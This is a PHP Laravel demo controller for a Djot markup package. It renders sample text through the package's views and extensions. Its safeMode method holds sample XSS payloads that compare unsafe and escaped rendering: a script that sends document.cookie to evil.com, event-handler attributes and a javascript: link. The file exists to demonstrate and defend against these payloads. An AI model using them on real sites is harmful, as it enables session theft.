<?php

declare(strict_types=1);

namespace App\Http\Controllers;

use App\Http\Requests\ArticleRequest;
use App\Models\Article;
use Illuminate\Http\Request;
use Illuminate\View\View;
use PhpCollective\LaravelDjot\Service\DjotConverterInterface;
use PhpCollective\LaravelDjot\Service\DjotManager;

class DemoController extends Controller
{
    private const SAMPLE_DJOT = <<<'DJOT'
    # Welcome to Djot

    This is a _paragraph_ with *strong emphasis* and _*both combined*_.

    ## Features

    - Clean, consistent syntax
    - Task lists: [x] Done, [ ] Todo
    - Much more!

    > Djot is designed to be easier to parse than Markdown.
    > — John MacFarlane

    ### Code Example

    ``` php
    $html = $djot->toHtml('Hello *world*!');
    ```

    Visit [djot.net](https://djot.net) for more.
    DJOT;

    private const USER_CONTENT = <<<'DJOT'
    ## User Comment

    This is _user submitted_ content.

    It uses *safe mode* to prevent XSS:

    <script>alert('xss')</script>

    The script tag above will be escaped.
    DJOT;

    public function index(): View
    {
        return view('demo.index');
    }

    public function bladeDirective(): View
    {
        return view('demo.blade_directive', [
            'djot_content' => self::SAMPLE_DJOT,
            'user_content' => self::USER_CONTENT,
        ]);
    }

    public function facade(): View
    {
        return view('demo.facade');
    }

    public function service(DjotConverterInterface $djot, DjotManager $manager): View
    {
        return view('demo.service', [
            'html' => $djot->toHtml(self::SAMPLE_DJOT),
            'text' => $djot->toText(self::SAMPLE_DJOT),
            'safe_html' => $manager->toHtml(self::USER_CONTENT, 'user_content'),
            'djot_source' => self::SAMPLE_DJOT,
            'user_source' => self::USER_CONTENT,
        ]);
    }

    public function form(Request $request, DjotConverterInterface $djot): View
    {
        $article = new Article();
        $article->title = $request->session()->get('article.title', '');
        $article->body = $request->session()->get('article.body', self::SAMPLE_DJOT);
        $article->comment = $request->session()->get('article.comment');

        $preview = $request->session()->get('article.preview');

        return view('demo.form', [
            'article' => $article,
            'preview' => $preview,
        ]);
    }

    public function formSubmit(ArticleRequest $request, DjotConverterInterface $djot): \Illuminate\Http\RedirectResponse
    {
        $data = $request->validated();
        $manager = app(DjotManager::class);

        $preview = [
            'title' => $data['title'],
            'body_html' => $djot->toHtml($data['body']),
            'comment_html' => !empty($data['comment'])
                ? $manager->toHtml($data['comment'], 'user_content')
                : null,
        ];

        return redirect()->route('form')
            ->with('article.title', $data['title'])
            ->with('article.body', $data['body'])
            ->with('article.comment', $data['comment'] ?? null)
            ->with('article.preview', $preview);
    }

    public function safeMode(DjotConverterInterface $djot, DjotManager $manager): View
    {
        $maliciousContent = <<<'DJOT'
        # User Post

        Normal content here.

        <script>document.location='https://evil.com/?cookie='+document.cookie</script>

        <img src="x" onerror="alert('XSS')">

        <div onmouseover="alert('XSS')">Hover me</div>

        [Click me](javascript:alert('XSS'))

        `<b>Raw HTML</b>`{=html}

        More normal content.
        DJOT;

        return view('demo.safe_mode', [
            'source' => $maliciousContent,
            'unsafe_html' => $djot->toHtml($maliciousContent),
            'safe_html' => $manager->toHtml($maliciousContent, 'user_content'),
        ]);
    }

    public function plainText(DjotConverterInterface $djot): View
    {
        return view('demo.plain_text', [
            'source' => self::SAMPLE_DJOT,
            'text' => $djot->toText(self::SAMPLE_DJOT),
        ]);
    }

    public function extensions(DjotManager $manager): View
    {
        $autolinkSource = <<<'DJOT'
        Check out https://djot.net for more info.

        Email us at hello@example.com for support.
        DJOT;

        $externalLinksSource = <<<'DJOT'
        Visit [our site](https://example.com) (internal) or [GitHub](https://github.com) (external).
        DJOT;

        $smartQuotesSource = <<<'DJOT'
        He said "Hello, world!" and she replied 'How are you?'

        It's a beautiful day -- don't you think?
        DJOT;

        $headingPermalinksSource = <<<'DJOT'
        # Introduction

        Some intro text.

        ## Getting Started

        More content here.

        ### Installation

        Install instructions.
        DJOT;

        $mentionsSource = <<<'DJOT'
        Thanks @dereuromark for the review!

        Also cc @jmacfarlane for the original Djot spec.
        DJOT;

        $tocSource = <<<'DJOT'
        {toc}

        # Chapter 1

        Content for chapter 1.

        ## Section 1.1

        Subsection content.

        ## Section 1.2

        More content.

        # Chapter 2

        Chapter 2 content.
        DJOT;

        $wikilinksSource = <<<'DJOT'
        See [[Home]] for the main page.

        Related: [[Getting Started]] and [[API Reference]].
        DJOT;

        $defaultAttrsSource = <<<'DJOT'
        Here's an image:

        ![Photo](https://placehold.co/150)

        And a table:

        | Name | Role |
        |------|------|
        | Alice | Admin |
        | Bob | User |

        A [link](https://example.com) with default class.
        DJOT;

        $frontmatterSource = <<<'DJOT'
        ---yaml
        title: My Document
        author: John Doe
        date: 2026-01-15
        ---

        # Document Title

        This content has YAML frontmatter.
        DJOT;

        $semanticSource = <<<'DJOT'
        Press [Ctrl+C]{kbd} to copy.

        The term [API]{dfn="Application Programming Interface"} is important.

        [HTML]{abbr="HyperText Markup Language"} is the foundation of the web.
        DJOT;

        $codeGroupSource = <<<'DJOT'
        ::: code-group
        ``` php [Composer]
        composer require php-collective/laravel-djot
        ```

        ``` bash [NPM]
        npm install @example/djot
        ```

        ``` yaml [Docker]
        services:
          app:
            image: php:8.2
        ```
        :::
        DJOT;

        $admonitionSource = <<<'DJOT'
        ::: note
        This is a note.
        :::

        {title="Custom Title"}
        ::: warning
        Be careful with this.
        :::

        ::: tip
        Djot supports admonitions out of the box.
        :::
        DJOT;

        return view('demo.extensions', [
            'autolink_source' => $autolinkSource,
            'autolink_html' => $manager->toHtml($autolinkSource),
            'external_links_source' => $externalLinksSource,
            'external_links_html' => $manager->toHtml($externalLinksSource),
            'smart_quotes_source' => $smartQuotesSource,
            'smart_quotes_html' => $manager->toHtml($smartQuotesSource),
            'heading_permalinks_source' => $headingPermalinksSource,
            'heading_permalinks_html' => $manager->toHtml($headingPermalinksSource),
            'mentions_source' => $mentionsSource,
            'mentions_html' => $manager->toHtml($mentionsSource, 'with_mentions'),
            'toc_source' => $tocSource,
            'toc_html' => $manager->toHtml($tocSource, 'with_toc'),
            'wikilinks_source' => $wikilinksSource,
            'wikilinks_html' => $manager->toHtml($wikilinksSource, 'with_wikilinks'),
            'default_attrs_source' => $defaultAttrsSource,
            'default_attrs_html' => $manager->toHtml($defaultAttrsSource, 'with_default_attrs'),
            'frontmatter_source' => $frontmatterSource,
            'frontmatter_html' => $manager->toHtml($frontmatterSource, 'with_frontmatter'),
            'semantic_source' => $semanticSource,
            'semantic_html' => $manager->toHtml($semanticSource, 'with_semantic'),
            'code_group_source' => $codeGroupSource,
            'code_group_html' => $manager->toHtml($codeGroupSource, 'with_code_group'),
            'admonition_source' => $admonitionSource,
            'admonition_html' => $manager->toHtml($admonitionSource, 'with_admonition'),
        ]);
    }
}
